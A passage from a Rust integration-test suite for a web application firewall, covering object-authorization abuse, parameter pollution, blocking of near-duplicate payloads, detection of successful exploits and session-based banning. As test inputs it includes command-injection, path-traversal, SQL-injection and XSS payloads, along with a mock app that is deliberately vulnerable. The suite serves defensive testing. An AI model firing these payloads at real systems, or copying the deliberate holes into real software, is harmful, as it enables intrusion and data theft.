}

#[tokio::test]
async fn bola_owned_objects_survive_a_restart() {
    let shop = start_shop().await;
    let dir = std::env::temp_dir().join(format!("pg-e2e-bola-persist-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("state.json");
    let config = |log: &str| {
        let extra = format!(
            "mode = \"detect\"\n[persistence]\npath = {:?}\ninterval_secs = 0",
            path.display().to_string()
        );
        bola_config(shop, &dir.join(log), &extra).replace(
            "[[bola.endpoints]]",
            "[bola]\nunowned = 3\nsequential = 0\n[[bola.endpoints]]",
        )
    };
    let stopped = |server: tokio::task::JoinHandle<Result<(), String>>| async {
        tokio::time::timeout(Duration::from_secs(10), server)
            .await
            .expect("graceful shutdown")
            .unwrap()
            .unwrap()
    };
    // first run: alice lists her orders
    let (addr, stop, server) = run_gateway(&config("one.jsonl")).await;
    let list = as_user(addr, "alice", "GET", "/api/orders?owner=alice").await;
    assert_eq!(list, StatusCode::OK);
    stop.send(()).unwrap();
    stopped(server).await;
    let saved = std::fs::read_to_string(dir.join("state.json.bola")).unwrap();
    let v: serde_json::Value = serde_json::from_str(&saved).unwrap();
    assert_eq!(v["users"].as_array().unwrap().len(), 1);
    assert!(
        !saved.contains("alice") && !saved.contains("\"100\""),
        "hashed"
    );
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(dir.join("state.json.bola"))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o777, 0o600);
    }

    // second run: she opens them straight away (a cached list); mallory does the same
    let (addr, stop, server) = run_gateway(&config("two.jsonl")).await;
    for user in ["alice", "mallory"] {
        for id in 100..105 {
            let s = as_user(addr, user, "GET", &format!("/api/orders/{id}")).await;
            assert_eq!(s, StatusCode::OK);
        }
    }
    let lines = log_lines(&dir.join("two.jsonl"), 10).await;
    let flagged: Vec<String> = bola_lines(&lines)
        .into_iter()
        .filter(|l| !l.2.is_null())
        .map(|l| l.1)
        .collect();
    assert_eq!(
        flagged,
        ["/api/orders/102", "/api/orders/103", "/api/orders/104"],
        "mallory's third foreign order on; none of alice's own"
    );
    assert_ne!(
        lines[9]["pattern_guard"]["user"],
        lines[0]["pattern_guard"]["user"]
    );
    stop.send(()).unwrap();
    stopped(server).await;
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn bola_ids_of_other_resources_never_vouch_and_never_push_out_owned_ones() {
    let shop = start_shop().await;
    let dir = std::env::temp_dir().join(format!("pg_gw_bola_ns_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("ns.jsonl");
    let _ = std::fs::remove_file(&log);
    let toml = bola_config(shop, &log, "mode = \"detect\"").replace(
        "[[bola.endpoints]]",
        "[bola]\nunowned = 3\n[[bola.endpoints]]",
    );
    let gw = start_gateway_toml(&toml).await;
    let a = gw.addr;
    let ok = StatusCode::OK;
    // alice lists her orders, loads the 2 000-product catalog (more than both of her
    // Bloom generations hold), then opens her orders
    assert_eq!(
        as_user(a, "alice", "GET", "/api/orders?owner=alice").await,
        ok
    );
    assert_eq!(as_user(a, "alice", "GET", "/api/products").await, ok);
    for id in 100..105 {
        let s = as_user(a, "alice", "GET", &format!("/api/orders/{id}")).await;
        assert_eq!(s, ok);
    }
    // mallory loads the catalog (products 1–2000 are not orders 1–2000), then reads
    // alice's orders
    assert_eq!(as_user(a, "mallory", "GET", "/api/products").await, ok);
    for id in 100..105 {
        let s = as_user(a, "mallory", "GET", &format!("/api/orders/{id}")).await;
        assert_eq!(s, ok);
    }
    let lines = log_lines(&log, 13).await;
    assert_eq!(lines.len(), 13);
    let flagged: Vec<(String, String)> = bola_lines(&lines)
        .into_iter()
        .filter(|l| !l.2.is_null())
        .map(|l| (l.0, l.1))
        .collect();
    let mallory = bola_lines(&lines)[7].0.clone();
    assert_eq!(
        flagged,
        ["/api/orders/102", "/api/orders/103", "/api/orders/104"]
            .map(|u| (mallory.clone(), u.to_string())),
        "mallory's third foreign order on; none of alice's own"
    );
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_bola_learned_ids_total 5"),
        "only alice's orders: {m}"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn bola_users_reach_their_own_objects_even_with_block_and_no_ip_is_banned() {
    let shop = start_shop().await;
    let dir = std::env::temp_dir().join(format!("pg_gw_bola_block_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("block.jsonl");
    let _ = std::fs::remove_file(&log);
    // the default thresholds; three enforced blocks would ban an IP. (The behavioural
    // engine trusts the address: this is about `[bola]` alone, and the engine would
    // stop a client walking through sixty orders in id order.)
    let guard = dir.join("guard.toml");
    std::fs::write(&guard, "[guard.actors.\"ip:127.0.0.1\"]\ntrusted = true\n").unwrap();
    let extra = format!(
        "mode = \"prevent\"\nguard_config = {:?}\n[bans]\nthreshold = 3",
        guard.display().to_string()
    );
    let toml = bola_config(shop, &log, &extra).replace(
        "[[bola.endpoints]]",
        "[bola]\naction = \"block\"\n[[bola.endpoints]]",
    );
    let gw = start_gateway_toml(&toml).await;
    let a = gw.addr;
    let ok = StatusCode::OK;
    // carol opens all sixty of her orders, twice: more than `distinct` (50), all hers
    assert_eq!(
        as_user(a, "carol", "GET", "/api/orders?owner=carol").await,
        ok
    );
    for round in 0..2 {
        for id in 400..460 {
            let s = as_user(a, "carol", "GET", &format!("/api/orders/{id}")).await;
            assert_eq!(s, ok, "round {round}, order {id}");
        }
    }
    // mallory, behind the same address, walks through other customers' orders: refused
    // from the fifth on, and only her
    assert_eq!(
        as_user(a, "mallory", "GET", "/api/orders?owner=mallory").await,
        ok
    );
    let mut refused = 0;
    for id in 100..110 {
        let s = as_user(a, "mallory", "GET", &format!("/api/orders/{id}")).await;
        refused += usize::from(s == StatusCode::FORBIDDEN);
    }
    assert_eq!(refused, 6);
    assert_eq!(
        as_user(a, "mallory", "GET", "/api/orders/302").await,
        ok,
        "hers"
    );
    assert_eq!(
        as_user(a, "carol", "GET", "/api/orders/459").await,
        ok,
        "the address isn't banned"
    );
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(!bans.contains("127.0.0.1"), "{bans}");
    let lines = log_lines(&log, 2 + 120 + 10 + 2).await;
    let blocked: Vec<&serde_json::Value> = lines
        .iter()
        .filter(|l| l["http"]["status"] == 403)
        .collect();
    assert_eq!(blocked.len(), 6);
    assert!(
        blocked
            .iter()
            .all(|l| l["pattern_guard"]["layer"] == "bola")
    );
    assert!(
        (lines.iter()).all(|l| !l["pattern_guard"]["reasons"].to_string().contains("banned")),
        "no ban"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn bola_parameter_pollution_variants_are_flagged() {
    let shop = start_shop().await;
    let dir = std::env::temp_dir().join(format!("pg_gw_bola_hpp_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("hpp.jsonl");
    let _ = std::fs::remove_file(&log);
    let gw = start_gateway_toml(&bola_config(shop, &log, "mode = \"detect\"")).await;
    let a = gw.addr;
    let ok = StatusCode::OK;
    assert_eq!(
        as_user(a, "mallory", "GET", "/api/orders?owner=mallory").await,
        ok
    );
    let padded = format!("/api/orders/301?{}id=102", "&".repeat(600));
    let form = "application/x-www-form-urlencoded";
    let json = "application/json";
    let requests: [(&str, &str, &str, &str, bool); 8] = [
        ("GET", &padded, form, "", true),
        ("GET", "/api/orders/301?id=301&id=102", form, "", true),
        ("PATCH", "/api/orders/301", form, "id=301&id=102", true),
        ("PATCH", "/api/orders/301", form, "id=102&id=301", true),
        (
            "PUT",
            "/api/orders/301",
            json,
            r#"{"id":301,"note":"x","id":102}"#,
            true,
        ),
        (
            "PUT",
            "/api/orders/301",
            json,
            r#"{"id":301,"note":"a&id=102"}"#,
            false,
        ),
        ("GET", "/api/orders/301?id=301&id=0301", form, "", false),
        ("PATCH", "/api/orders/301", form, "id=301&note=x", false),
    ];
    for (method, path, ct, body, _) in &requests {
        let s = as_user_with(a, "mallory", method, path, ct, body).await;
        assert_eq!(s, ok, "detect mode");
    }
    let lines = log_lines(&log, 1 + requests.len()).await;
    let bola = bola_lines(&lines);
    for (i, (method, path, _, body, want)) in requests.iter().enumerate() {
        let got = &bola[i + 1].2;
        if *want {
            assert_eq!(
                got["signals"],
                serde_json::json!(["pollution"]),
                "{method} {path} {body}"
            );
        } else {
            assert!(got.is_null(), "{method} {path} {body}: {got}");
        }
    }
    let _ = std::fs::remove_dir_all(&dir);
}

// ---- [waf.near_duplicate] ----

/// `application/x-www-form-urlencoded` value: every byte but letters and digits escaped.
fn form_value(v: &str) -> String {
    use std::fmt::Write as _;
    let mut out = String::new();
    for b in v.bytes() {
        if b.is_ascii_alphanumeric() {
            out.push(char::from(b));
        } else {
            let _ = write!(out, "%{b:02X}");
        }
    }
    out
}

#[tokio::test]
async fn near_duplicates_of_a_blocked_payload_block_and_ban_the_iterating_client() {
    let gw = start_gateway("").await; // [waf.near_duplicate] is on by default
    let form = [("content-type", "application/x-www-form-urlencoded")];
    let post = |ip: &'static str, host: &str| {
        let body = format!("host={}", form_value(host));
        async move {
            send(
                gw.addr,
                "POST",
                "/tools/ping",
                &[form[0], ("x-forwarded-for", ip)],
                &body,
            )
            .await
            .status
        }
    };
    let attacker = "203.0.113.60";
    assert_eq!(post(attacker, "127.0.0.1; id").await, StatusCode::FORBIDDEN);
    // the payload with its trigger hidden still looks like command injection (score 5,
    // below block_score): blocked for this client only, as a near-duplicate (with an
    // argument: `127.0.0.1; i\d` alone is a whole command line, blocked by itself)
    assert_eq!(
        post("203.0.113.62", "127.0.0.1; i\\d x").await,
        StatusCode::OK,
        "a client without a block is not affected"
    );
    assert_eq!(
        post(attacker, "127.0.0.1; i\\d x").await,
        StatusCode::FORBIDDEN
    );
    // edits that hide it completely (score 0) are counted; the fifth bans the client
    for n in [9, 8, 7, 6, 5] {
        post(attacker, &format!("127.0.0.1; i${n}d")).await;
    }
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(
        bans.contains(attacker) && bans.contains("near-duplicates of a blocked payload"),
        "{bans}"
    );
    let shop = |ip: &'static str| async move {
        send(gw.addr, "GET", "/shop", &[("x-forwarded-for", ip)], "")
            .await
            .status
    };
    assert_eq!(shop(attacker).await, StatusCode::FORBIDDEN, "banned");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_near_duplicates_total{result=\"block\"} 1")
            && m.contains("pattern_guard_near_duplicates_total{result=\"ban\"} 1"),
        "{m}"
    );

    // A person whose message was blocked by mistake edits out the trigger, sends the
    // edit several times and edits it once more: never blocked, never banned. After a
    // block the behavioural engine challenges the client, which a browser solves: the
    // person holds a clearance cookie, which lifts challenges and delays, never a block.
    let person = "203.0.113.61";
    let clearance = (gw.state.compiled().challenger).clearance_cookie(person.parse().unwrap());
    let cookie = clearance.split(';').next().unwrap().to_string();
    let message = |text: &str| {
        let body = format!("message={}", form_value(text));
        let cookie = cookie.clone();
        async move {
            let headers = [form[0], ("x-forwarded-for", person), ("cookie", &cookie)];
            send(gw.addr, "POST", "/support", &headers, &body)
                .await
                .status
        }
    };
    assert_eq!(
        message("Hi, my script calls /usr/bin/id and fails. Can you help? Thanks, O'Brien").await,
        StatusCode::FORBIDDEN,
        "the false positive this test starts from"
    );
    for _ in 0..6 {
        assert_eq!(
            message("Hi, my script calls the id command and fails. Can you help? Thanks, O'Brien")
                .await,
            StatusCode::OK
        );
    }
    assert_eq!(
        message("Hi, my script runs the id command and it fails. Can you help? Thanks, O'Brien")
            .await,
        StatusCode::OK
    );
    let headers = [("x-forwarded-for", person), ("cookie", cookie.as_str())];
    let r = send(gw.addr, "GET", "/shop", &headers, "").await;
    assert_eq!(r.status, StatusCode::OK);
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(!bans.contains(person), "{bans}");
    // the attacker's 5 edits were counted; the person's 2 distinct ones are counted
    // when MinHash estimates them similar enough (its key is random per process, and
    // these edits sit near `similarity`), but never blocked: still the one block
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    let metric = |result: &str| -> u64 {
        let name = format!("pattern_guard_near_duplicates_total{{result=\"{result}\"}} ");
        (m.lines())
            .find_map(|l| l.strip_prefix(name.as_str()))
            .and_then(|v| v.trim().parse().ok())
            .unwrap_or_else(|| panic!("{name} missing: {m}"))
    };
    assert!((5..=7).contains(&metric("count")), "{m}");
    assert_eq!((metric("block"), metric("ban")), (1, 1), "{m}");
}

/// A search box that sends every keystroke: after a false positive, the person's typing
/// makes many near-duplicates of the blocked value, and none of them may ban.
#[tokio::test]
async fn near_duplicates_never_ban_a_person_typing_in_a_search_box() {
    let gw = start_gateway("").await;
    let person = "203.0.113.63";
    let clearance = (gw.state.compiled().challenger).clearance_cookie(person.parse().unwrap());
    let cookie = clearance.split(';').next().unwrap().to_string();
    let search = |q: String| {
        let cookie = cookie.clone();
        async move {
            let path = format!("/search?q={}&page=1", form_value(&q));
            let headers = [("x-forwarded-for", person), ("cookie", cookie.as_str())];
            send(gw.addr, "GET", &path, &headers, "").await.status
        }
    };
    let blocked = "error when my script calls /usr/bin/id on the build server";
    assert_eq!(
        search(blocked.into()).await,
        StatusCode::FORBIDDEN,
        "the false positive this test starts from"
    );
    // the path selected and deleted, a word typed in its place one key at a time, a typo
    // fixed, more typed at the end and some of it deleted again
    let mut q = "error when my script calls  on the build server".to_string();
    let mut sent = vec![q.clone()];
    let at = q.find("  on").unwrap() + 1;
    for (i, ch) in "the id tool".chars().enumerate() {
        q.insert(at + i, ch);
        sent.push(q.clone());
    }
    q.insert(at + 3, 'x');
    sent.push(q.clone());
    q.remove(at + 3);
    sent.push(q.clone());
    for ch in " today please".chars() {
        q.push(ch);
        sent.push(q.clone());
    }
    for _ in 0..8 {
        q.pop();
        sent.push(q.clone());
    }
    for q in sent {
        assert_eq!(search(q.clone()).await, StatusCode::OK, "{q}");
    }
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(!bans.contains(person), "{bans}");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_near_duplicates_total{result=\"count\"} 1")
            && m.contains("pattern_guard_near_duplicates_total{result=\"ban\"} 0"),
        "only deleting the path counted: {m}"
    );
}

#[tokio::test]
async fn near_duplicates_in_detect_mode_are_logged_not_enforced() {
    let gw = start_gateway("mode = \"detect\"").await;
    let body = |host: &str| format!("host={}", form_value(host));
    let hdrs = [
        ("content-type", "application/x-www-form-urlencoded"),
        ("x-forwarded-for", "203.0.113.70"),
    ];
    for host in ["127.0.0.1; id", "127.0.0.1; i\\d x", "127.0.0.1; i$9d"] {
        let r = send(gw.addr, "POST", "/tools/ping", &hdrs, &body(host)).await;
        assert_eq!(r.status, StatusCode::OK, "detect mode never interferes");
    }
    for n in [8, 7, 6, 5] {
        send(
            gw.addr,
            "POST",
            "/tools/ping",
            &hdrs,
            &body(&format!("127.0.0.1; i${n}d")),
        )
        .await;
    }
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_near_duplicates_total{result=\"block\"} 1")
            && m.contains("pattern_guard_near_duplicates_total{result=\"ban\"} 1"),
        "{m}"
    );
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(
        !bans.contains("203.0.113.70"),
        "no ban in detect mode: {bans}"
    );
}

// ---- [exploit_detection] ----

/// A small vulnerable application: `/item?id=` lists every item when the id isn't a
/// number (a tautology got through), `/file?name=` serves `/etc/passwd` to a traversal
/// (as a download),
/// `/tutorial` shows passwd lines to everyone (documentation), `/report` takes as long as
/// `?wait_ms=` says (a time-based injection).
async fn start_vulnerable_app() -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            tokio::spawn(async move {
                let svc = service_fn(|req: Request<hyper::body::Incoming>| async move {
                    let q = req.uri().query().unwrap_or("").to_string();
                    let arg = |name: &str| {
                        q.split('&')
                            .find_map(|p| p.strip_prefix(&format!("{name}=")))
                            .unwrap_or("")
                            .to_string()
                    };
                    let html = |body: String| {
                        let mut r = Response::new(Full::new(Bytes::from(format!(
                            "<!doctype html><html><head><title>Shop</title></head><body>{body}</body></html>"
                        ))));
                        r.headers_mut()
                            .insert("content-type", "text/html; charset=utf-8".parse().unwrap());
                        Ok::<_, Infallible>(r)
                    };
                    match req.uri().path() {
                        "/item" => {
                            let id = arg("id");
                            // a number: that item; an expression (`1 or 1 like 1`, a
                            // tautology that got through): every item; other text: none
                            let n = if id.bytes().all(|b| b.is_ascii_digit()) {
                                1
                            } else if id.contains("%20") || id.contains('+') {
                                8
                            } else {
                                0
                            };
                            let items = (0..n)
                                .map(|i| format!("<li>Item {i}: espresso cup, 4.50</li>"))
                                .collect::<Vec<_>>()
                                .concat();
                            html(format!("<ul>{items}</ul>"))
                        }
                        "/file" if arg("name").contains("passwd") => {
                            // served as a download, like `readfile()` behind a file endpoint
                            let mut r = Response::new(Full::new(Bytes::from(
                                "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n",
                            )));
                            r.headers_mut().insert(
                                "content-type",
                                "application/octet-stream".parse().unwrap(),
                            );
                            Ok(r)
                        }
                        "/file" => html("<p>Quarterly report</p>".into()),
                        "/tutorial" => html(
                            "<p>Each line of /etc/passwd looks like <code>root:x:0:0:root:/root:/bin/bash</code>.</p>"
                                .into(),
                        ),
                        "/report" => {
                            let ms: u64 = arg("wait_ms").parse().unwrap_or(0);
                            tokio::time::sleep(Duration::from_millis(ms.min(5000))).await;
                            html("<p>Report</p>".into())
                        }
                        _ => html("<p>Home</p>".into()),
                    }
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

const EXPLOIT_CFG: &str = "[response_inspection]\nenabled = true\n[exploit_detection]\nenabled = true\naction = \"block\"\nslow_secs = 1.0\n";

#[tokio::test]
async fn answers_that_show_an_exploit_worked_are_replaced_and_the_client_banned() {
    let gw = start_gateway_for(start_vulnerable_app().await, EXPLOIT_CFG).await;
    let get = |ip: &'static str, path: &'static str| async move {
        send(gw.addr, "GET", path, &[("x-forwarded-for", ip)], "").await
    };
    // customers teach the routes what their answers look like
    let customers = [
        "198.51.100.1",
        "198.51.100.2",
        "198.51.100.3",
        "198.51.100.5",
    ];
    for (i, ip) in customers.iter().enumerate() {
        for path in [
            "/item?id=1",
            "/item?id=2",
            "/item?id=3",
            "/report?wait_ms=10",
        ] {
            let r = get(ip, path).await;
            assert_eq!(r.status, StatusCode::OK, "{i} {path}");
        }
    }
    // a traversal the WAF scores low (two steps to a name no list knows): the answer is
    // /etc/passwd, to a request that asked for it
    let r = get("203.0.113.80", "/file?name=../../passwd").await;
    assert_eq!(r.status, StatusCode::INTERNAL_SERVER_ERROR);
    assert!(!r.body.contains("root:x:0:0"), "{}", r.body);
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(
        bans.contains("203.0.113.80") && bans.contains("exploit:unix_passwd"),
        "{bans}"
    );
    // documentation that shows the same text to a request that didn't ask for it passes
    let r = get("198.51.100.9", "/tutorial").await;
    assert_eq!(r.status, StatusCode::OK);
    assert!(r.body.contains("root:x:0:0"));
    // An attacker whose payload was blocked rewrites it until the WAF misses it (the
    // client is a probe from then on, whatever it sends); its tautology dumps the table.
    // It solves challenges, so it holds a clearance.
    let attacker = "203.0.113.81";
    let clearance = (gw.state.compiled().challenger).clearance_cookie(attacker.parse().unwrap());
    let cookie = clearance.split(';').next().unwrap().to_string();
    let hdrs = [("x-forwarded-for", attacker), ("cookie", cookie.as_str())];
    let r = send(
        gw.addr,
        "GET",
        "/item?id=1%20UNION%20SELECT%20password%20FROM%20users",
        &hdrs,
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "the WAF blocks this one");
    let r = send(
        gw.addr,
        "GET",
        "/item?id=1%20OR%201%20IN%20(1)--%20-",
        &hdrs,
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::INTERNAL_SERVER_ERROR, "{}", r.body);
    assert!(!r.body.contains("Item 7"), "{}", r.body);
    // A tautology the WAF sees nothing in, from an address without any history: `id` has
    // been an integer in every clean request, so text there is a weak probe, and its
    // answer lists the table.
    let r = get("203.0.113.83", "/item?id=1%20or%201%20like%201").await;
    assert_eq!(r.status, StatusCode::INTERNAL_SERVER_ERROR, "{}", r.body);
    // a customer's ordinary request is unaffected
    assert_eq!(
        get("198.51.100.4", "/item?id=3").await.status,
        StatusCode::OK
    );
    // a broken link with a text id is a weak probe too, answered like any missing item
    let r = get("198.51.100.4", "/item?id=espresso-cup").await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    for line in [
        "pattern_guard_exploit_successes_total{kind=\"output\"} 1",
        "pattern_guard_exploit_successes_total{kind=\"records\"} 2",
        "pattern_guard_exploit_answers_replaced_total 3",
        "pattern_guard_blocked_total{layer=\"exploit\"} 3",
    ] {
        assert!(m.contains(line), "{line}: {m}");
    }
}

#[tokio::test]
async fn exploit_detection_in_detect_mode_and_in_log_action_only_logs() {
    for extra in [
        format!("mode = \"detect\"\n{EXPLOIT_CFG}"),
        EXPLOIT_CFG.replace("action = \"block\"", "action = \"log\""),
    ] {
        let gw = start_gateway_for(start_vulnerable_app().await, &extra).await;
        let r = send(
            gw.addr,
            "GET",
            "/file?name=../../passwd",
            &[("x-forwarded-for", "203.0.113.82")],
            "",
        )
        .await;
        assert_eq!(r.status, StatusCode::OK, "{extra}");
        assert!(r.body.contains("root:x:0:0"));
        let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
        assert!(!bans.contains("203.0.113.82"), "{bans}");
        let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
        assert!(
            m.contains("pattern_guard_exploit_successes_total{kind=\"output\"} 1")
                && m.contains("pattern_guard_exploit_answers_replaced_total 0"),
            "{m}"
        );
    }
}

// ---- [sessions] ----

#[tokio::test]
async fn a_session_through_recon_probe_and_mutation_is_banned_and_its_account_blocked() {
    let gw = start_gateway("[sessions]\nenabled = true\naction = \"block\"\n").await;
    let get = |ip: &'static str, path: &'static str, auth: Option<&'static str>| async move {
        let mut h = vec![("x-forwarded-for", ip)];
        if let Some(a) = auth {
            h.push(("authorization", a));
        }
        send(gw.addr, "GET", path, &h, "").await.status
    };
    const XSS: &str = "/search?q=%3Cscript%3Ealert(1)%3C/script%3E";
    const SQLI: &str = "/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users--";
    // one address: robots.txt, an XSS payload, then SQL injection (a second class)
    let ip = "203.0.113.90";
    assert_eq!(get(ip, "/robots.txt", None).await, StatusCode::OK);
    assert_eq!(get(ip, XSS, None).await, StatusCode::FORBIDDEN);
    assert_eq!(get(ip, SQLI, None).await, StatusCode::FORBIDDEN);
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(
        bans.contains(ip) && bans.contains("session:recon>probe>mutation"),
        "{bans}"
    );
    // an agent that rotates its address but keeps its token is one session: its token
    // is blocked from every address, the addresses that never decided are not banned
    let token = Some("Bearer eyJhbGciOiJIUzI1NiJ9.agent-token.sig");
    assert_eq!(
        get("198.51.100.91", "/openapi.json", token).await,
        StatusCode::OK
    );
    assert_eq!(
        get("198.51.100.92", XSS, token).await,
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        get("198.51.100.93", SQLI, token).await,
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        get("198.51.100.94", "/", token).await,
        StatusCode::FORBIDDEN
    );
    assert_eq!(get("198.51.100.94", "/", None).await, StatusCode::OK);
    let other = Some("Bearer eyJhbGciOiJIUzI1NiJ9.a-customer.sig");
    assert_eq!(get("198.51.100.95", "/", other).await, StatusCode::OK);
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_sessions_decided_total 2")
            && m.contains("pattern_guard_session_account_blocks_total 1")
            && m.contains("pattern_guard_blocked_total{layer=\"session\"} 1"),
        "{m}"
    );
    // A person whose search was blocked by mistake, who then edits it and browses on,
    // is never decided: a false positive is a probe, an edit is no mutation.
    let person = "203.0.113.95";
    let clearance = (gw.state.compiled().challenger).clearance_cookie(person.parse().unwrap());
    let cookie = clearance.split(';').next().unwrap().to_string();
    let h = [("x-forwarded-for", person), ("cookie", cookie.as_str())];
    let r = send(
        gw.addr,
        "GET",
        "/search?q=how+to+call+/usr/bin/id+from+a+script",
        &h,
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "the false positive");
    for path in [
        "/search?q=how+to+call+the+id+command+from+a+script",
        "/",
        "/products",
        "/cart",
    ] {
        assert_eq!(
            send(gw.addr, "GET", path, &h, "").await.status,
            StatusCode::OK,
            "{path}"
        );
    }
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(!bans.contains(person), "{bans}");
}

#[tokio::test]
async fn sessions_in_detect_mode_or_with_log_only_log() {
    for extra in [
        "mode = \"detect\"\n[sessions]\nenabled = true\naction = \"block\"\n",
        "[sessions]\nenabled = true\n",
    ] {
        let gw = start_gateway(extra).await;
        let ip = "203.0.113.96";
        for path in [
            "/robots.txt",
            "/search?q=%3Cscript%3Ealert(1)%3C/script%3E",
            "/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users--",
        ] {
            send(gw.addr, "GET", path, &[("x-forwarded-for", ip)], "").await;
        }
        let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
        assert!(!bans.contains("session:"), "{extra}: {bans}");
        let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
        assert!(
            m.contains("pattern_guard_sessions_decided_total 1"),
            "{extra}: {m}"
        );
    }
}

// ---- [websocket] ----

/// An upstream that accepts a WebSocket upgrade on any path and echoes the bytes it
/// gets; without the upgrade headers it answers 426.
async fn start_ws_upstream() -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            tokio::spawn(async move {
                let svc = service_fn(|mut req: Request<hyper::body::Incoming>| async move {
                    let upgrade = req
                        .headers()
                        .get("upgrade")
                        .is_some_and(|v| v.as_bytes().eq_ignore_ascii_case(b"websocket"));
                    if !upgrade {
                        let mut r = Response::new(Full::new(Bytes::from("upgrade required")));
                        *r.status_mut() = StatusCode::UPGRADE_REQUIRED;
                        return Ok::<_, Infallible>(r);
                    }
                    let on = hyper::upgrade::on(&mut req);
                    tokio::spawn(async move {
                        if let Ok(io) = on.await {
                            let mut io = TokioIo::new(io);
                            let mut buf = [0u8; 64];
                            use tokio::io::{AsyncReadExt, AsyncWriteExt};
                            while let Ok(n) = io.read(&mut buf).await {
                                if n == 0 || io.write_all(&buf[..n]).await.is_err() {
                                    break;
                                }
                            }
                        }
                    });
                    let mut r = Response::new(Full::new(Bytes::new()));
                    *r.status_mut() = StatusCode::SWITCHING_PROTOCOLS;
                    r.headers_mut()
                        .insert("connection", "upgrade".parse().unwrap());
                    r.headers_mut()
                        .insert("upgrade", "websocket".parse().unwrap());
                    Ok(r)
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .with_upgrades()
                    .await;
            });
        }
    });
    addr
}

/// A WebSocket handshake on a raw connection: the status line, and the stream to talk on.
async fn ws_handshake(gw: SocketAddr, path: &str, ip: &str) -> (String, tokio::net::TcpStream) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut s = tokio::net::TcpStream::connect(gw).await.unwrap();
    let req = format!(
        "GET {path} HTTP/1.1\r\nHost: shop.example\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n\
         Sec-WebSocket-Version: 13\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n\
         X-Forwarded-For: {ip}\r\n\r\n"
    );
    // a connection over the per-IP cap is closed unanswered: an empty status line
    let _ = s.write_all(req.as_bytes()).await;
    let mut head = Vec::new();
    let mut b = [0u8; 1];
    while !head.ends_with(b"\r\n\r\n") {
        if !matches!(s.read(&mut b).await, Ok(1)) {
            break;
        }
        head.push(b[0]);
    }
    let head = String::from_utf8_lossy(&head).into_owned();
    (head.lines().next().unwrap_or("").to_string(), s)
}

#[tokio::test]
async fn websocket_upgrades_are_judged_then_tunnelled() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let up = start_ws_upstream().await;
    let gw = start_gateway_for(up, "[websocket]\nenabled = true\npaths = [\"/ws\"]\n").await;
    // an allowed handshake: 101, then bytes both ways
    let (status, mut s) = ws_handshake(gw.addr, "/ws/chat", "198.51.100.30").await;
    assert!(status.contains("101"), "{status}");
    s.write_all(b"hello through the gateway").await.unwrap();
    let mut buf = [0u8; 64];
    let n = s.read(&mut buf).await.unwrap();
    assert_eq!(&buf[..n], b"hello through the gateway");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_websocket_tunnels 1")
            && m.contains("pattern_guard_websocket_upgrades_total{result=\"tunnelled\"} 1"),
        "{m}"
    );
    drop(s);
    // the handshake is inspected like any request
    let (status, _) = ws_handshake(
        gw.addr,
        "/ws/chat?room=1%27%20UNION%20SELECT%20password%20FROM%20users--",
        "198.51.100.31",
    )
    .await;
    assert!(status.contains("403"), "{status}");
    // a path not listed doesn't upgrade: the app answers the plain request
